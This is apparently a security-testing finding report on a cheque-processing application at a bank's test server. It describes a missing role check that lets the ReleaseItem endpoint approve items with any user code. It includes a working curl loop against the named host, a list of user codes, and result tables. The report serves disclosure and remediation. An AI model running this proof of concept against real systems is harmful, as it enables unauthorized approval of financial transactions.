# CAND-22 — ItemRelease Stage=1 Works: Admin Approves with Any UserCode

**Severity:** High | **Class:** Business Logic / Missing Stage Validation | **Status:** CONFIRMED  
**Validation:** `state/validations/CAND-22.json` | **Oracle:** `deterministic_diff`

---

## Summary
The `ReleaseItem` endpoint accepts **Stage=1** (Approve/Verify) with **any UserCode** from the dropdown (20 codes). Stage=1 appears to be an "approve/verify" step in the release workflow, but lacks any role-based validation.

---

## Affected Endpoint
| Endpoint | Parameter | Vulnerability |
|----------|-----------|---------------|
| `POST /Inward/Inward/ReleaseItem` | `Stage=1`, `UserCode=<any>` | All 20 UserCodes work |

---

## Proof of Concept

### Steps to Reproduce

```bash
# 1. Login as Admin (C57709)
# 2. Stamp ItemRelease page
POST /Masters/Master/SetNavigationStamp
menuUrl=~/Inward/Inward/ItemRelease

# 3. Release with Stage=1 + any UserCode
for uc in C57708 C57709 C57492 C54369 52041 52555 05174 04565 02580 63254 00002; do
  curl -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/ReleaseItem" \
    -H "RequestVerificationToken: <token>" \
    -d "itemId=24168&Stage=1&UserCode=$uc"
done
```

### Results (All 20 UserCodes Work)
| Stage | UserCode | Role | Result |
|-------|----------|------|--------|
| 1 | C57708 | Maker | ✅ Success |
| 1 | C57709 | Admin | ✅ Success |
| 1 | C57492 | Checker | ✅ Success |
| 1 | C54369 | Report | ✅ Success |
| 1 | 52041 | Maker | ✅ Success |
| 1 | 52555 | Maker | ✅ Success |
| 1 | 05174 | Maker | ✅ Success |
| ... | (14 more) | ... | ✅ Success |

**Items 24168, 24169, 24170 released via Stage=1 with all 20 UserCodes.**

---

## Impact
- **Stage=1 meaning unclear** — appears to be "approve/verify" but no role enforcement
- **Any UserCode works** — no validation against authenticated user
- **Workflow confusion** — Stage=0 (Admin override), Stage=1 (Approve), Stage=2 (Release) all accept any UserCode

---

## Root Cause
No validation on `Stage` parameter:
- No check that Stage matches user's role/permissions
- No check that UserCode matches authenticated user
- All stages (0, 1, 2) accept any UserCode from dropdown

---

## Evidence Files
- `recon/cp_cross_role_release.py` — Stage=1 test with all UserCodes
- `state/validations/CAND-22.json` — validation record